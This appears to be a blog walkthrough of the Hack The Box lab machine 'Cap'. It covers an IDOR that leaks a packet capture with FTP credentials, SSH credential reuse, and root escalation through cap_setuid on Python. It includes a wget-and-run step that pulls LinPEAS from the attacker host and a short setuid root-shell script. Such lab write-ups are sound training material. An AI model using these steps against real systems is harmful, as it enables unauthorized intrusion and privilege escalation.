---
title: HTB Cap
date: 2026-11-29
categories:
  - Web
  - HTB
tags:
  - Web
cover: /images/cap.png
---
 
Walkthrough of **Cap**, an easy-difficulty Linux box from Hack The Box. The intended path involves an insecure direct object reference (IDOR) in a web-based "security dashboard" that leaks packet captures, credential reuse against FTP/SSH, and privilege escalation via a misconfigured `CAP_SETUID` capability on the Python interpreter.
 
<!-- more -->
 
## Summary
 
| Stage | Technique |
|---|---|
| Enumeration | `nmap` service scan, FTP anonymous login check |
| Initial access | IDOR on `/data/<id>` exposing a PCAP with FTP credentials in cleartext |
| User | Credential reuse (FTP → SSH) as `nathan` |
| Privilege escalation | Abuse of `CAP_SETUID` on `/usr/bin/python3.8` |
 
## Reconnaissance
 
Starting with a standard service scan:
 
```bash
nmap -sC -sV 10.129.96.89
```
 
```bash
Starting Nmap 7.95 ( https://nmap.org ) at 2026-11-29 14:13 EAT
Nmap scan report for 10.129.96.89
Host is up (0.16s latency).
Not shown: 997 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0d:27:d5:75 (RSA)
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
|_  256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
80/tcp open  http    Gunicorn
|_http-title: Security Dashboard
|_http-server-header: gunicorn
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
 
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 28.74 seconds
```
 
Three ports are open: **FTP (21)**, **SSH (22)**, and **HTTP (80)**. FTP is running `vsftpd 3.0.3` and SSH is `OpenSSH 8.2p1`.
 
First check: does FTP allow anonymous access?
 
```bash
leshipai@debian:~$ ftp 10.129.96.89
Connected to 10.129.96.89.
220 (vsFTPd 3.0.3)
Name (10.129.96.89:leshipai): anonymous
331 Please specify the password.
Password:
530 Login incorrect.
ftp: Login failed
```
 
No luck — anonymous login is disabled. Moving on to the web application.
 
## Auditing the Web Application
 
The site on port 80 presents a "Security Dashboard" and we're already authenticated as a user named `Nathan`. The sign-out and settings links under his profile are non-functional, suggesting the session is hardcoded for demo purposes.
 
![Security Dashboard landing page](images/fgfdghgh.png)
 
The sidebar exposes three paths:
 
![Sidebar navigation](images/klkhjlkhjlkjlkjl.png)
 
- **`/capture`** → redirects to `/data/<id>`, a page labelled "Security Snapshot" that displays a 5-second packet capture and a summary of the traffic.
  ![Security Snapshot page](images/hkljkhlujkhlhj.png)
- **`/download/<id>`** → downloads the PCAP file currently shown on `/data/<id>`, saved as `<id>.pcap`.
- **`/ip`** → displays the output of `ifconfig`.
- **`/netstat`** → displays the output of `netstat`.
These are the only paths reachable from the UI. To look for hidden endpoints, I ran `ffuf` against the host with a standard `dirb` wordlist, but nothing additional turned up.
 
## Exploitation
 
Given the limited surface area, the `<id>` parameter in `/capture`, `/data`, and `/download` was the most promising lead — it strongly suggested the capture objects were being referenced sequentially rather than by an unguessable token, which is a classic setup for an IDOR.
 
I fed the parameter through Burp Suite Intruder and iterated over a range of IDs on `/data`. A sweep from `1` to `200` turned up nothing, but starting from `0` immediately produced a result.
 
`/data/0` returns a capture that doesn't belong to the current session:
 
![First accessible capture at /data/0](images/khjljpjghjhgj.png)
 
Downloading the associated PCAP and opening it in Wireshark reveals an FTP authentication handshake for the user `nathan`, with the username and password sent in cleartext — as expected for plaintext FTP:
 
![FTP credentials visible in Wireshark](images/khjkhjlhkl.png)
 
Testing those credentials against the FTP service:
 
```bash
leshipai@debian:~$ ftp 10.129.96.89
Connected to 10.129.96.89.
220 (vsFTPd 3.0.3)
Name (10.129.96.89:leshipai): nathan
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls -la
229 Entering Extended Passive Mode (|||27762|)
150 Here comes the directory listing.
drwxr-xr-x    3 1001     1001         4096 May 27  2021 .
drwxr-xr-x    3 0        0            4096 May 23  2021 ..
lrwxrwxrwx    1 0        0               9 May 15  2021 .bash_history -> /dev/null
-rw-r--r--    1 1001     1001          220 Feb 25  2020 .bash_logout
-rw-r--r--    1 1001     1001         3771 Feb 25  2020 .bashrc
drwx------    2 1001     1001         4096 May 23  2021 .cache
-rw-r--r--    1 1001     1001          807 Feb 25  2020 .profile
lrwxrwxrwx    1 0        0               9 May 27  2021 .viminfo -> /dev/null
-r--------    1 1001     1001           33 Nov 29 11:12 user.txt
226 Directory send OK.
ftp> get user.txt
local: user.txt remote: user.txt
229 Entering Extended Passive Mode (|||64059|)
150 Opening BINARY mode data connection for user.txt (33 bytes).
100% |****************************************************************| 33     4.19 KiB/s   00:00 ETA
226 Transfer complete.
33 bytes received in 00:00 (0.18 KiB/s)
ftp>
```
 
The credentials work, and `user.txt` is retrieved directly from the FTP home directory.
 
**Root cause:** an IDOR on `/data/<id>` allows any authenticated session to pull another user's packet capture simply by guessing or iterating the numeric ID — no ownership check is performed server-side. Because the captured traffic includes an FTP login, this indirectly exposes `nathan`'s credentials in plaintext.
 
## Privilege Escalation
 
The same credentials work over SSH, giving a proper interactive shell as `nathan`:
 
```bash
nathan@cap:~$ id
uid=1001(nathan) gid=1001(nathan) groups=1001(nathan)
```
 
To enumerate privilege escalation vectors, I used LinPEAS. On the attacking host, in the directory containing the script:
 
```bash
# Serve linpeas.sh from the attacker machine
wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh
sudo python3 -m http.server 80
```
 
On the target, fetch and run it:
 
```bash
nathan@cap:~$ wget 10.10.15.133/linpeas.sh
nathan@cap:~$ chmod +x linpeas.sh
nathan@cap:~$ ./linpeas.sh
```
 
LinPEAS color-codes its findings by likely impact:
 
```
RED/YELLOW   : ~95% chance of being a viable privilege escalation vector
RED          : worth investigating
Light Cyan   : users with an interactive shell
Blue         : users without a shell / mounted devices
Green        : common artifacts (users, groups, SUID/SGID, mounts, cron jobs, shell scripts)
Light Magenta: the current username
```
 
The scan flags Linux capabilities as a likely escalation path:
 
![LinPEAS flagging a capability-based PE vector](images/jkjhklhjlkhjggl.png)
 
![Capability details for the Python binary](images/ljkfdfdddgrfhgfg.png)
 
Specifically, `/usr/bin/python3.8` has `cap_setuid+ep` set. Per the capabilities documentation:
 
> `CAP_SETUID` is a Linux capability that allows a process to arbitrarily change its user ID (UID) — including switching to UID 0 (root) — bypassing standard permission checks.
 
Since this capability is attached directly to the Python binary, any script run with that interpreter inherits the ability to set its own UID to 0. A minimal exploit:
 
```python
# exp.py
import os
os.setuid(0)
os.system("/bin/sh")
```
 
Running it drops a root shell:
 
```bash
nathan@cap:~$ python3 exp.py
# ls
copy_fail_exp.py  exp.py  linpeas.sh  snap  user.txt
# pwd
/home/nathan
# cd /root
# ls
root.txt  snap
# cat root.txt
f92ec86415459b7267acac721b5ab03f
```
 
**Root cause:** the `cap_setuid` capability was mistakenly granted to the Python 3.8 binary (likely via `setcap cap_setuid+ep /usr/bin/python3.8`), rather than to a specific, narrowly-scoped executable. Since Python can execute arbitrary code, this is effectively equivalent to handing `nathan` unrestricted root access.
 
## Takeaways
 
- **IDOR:** sequential, unauthenticated-by-object-ownership identifiers (`/data/<id>`) let any logged-in user enumerate other sessions' data. Object-level authorization checks should accompany any session-scoped resource.
- **Cleartext protocols:** FTP transmits credentials in plaintext; capturing or replaying that traffic is often enough to pivot into other services reusing the same credentials.
- **Linux capabilities:** `setcap` should only ever be applied to purpose-built binaries, never to general-purpose interpreters like `python`, `perl`, or `node` — doing so is functionally equivalent to a root-owned SUID shell.
 
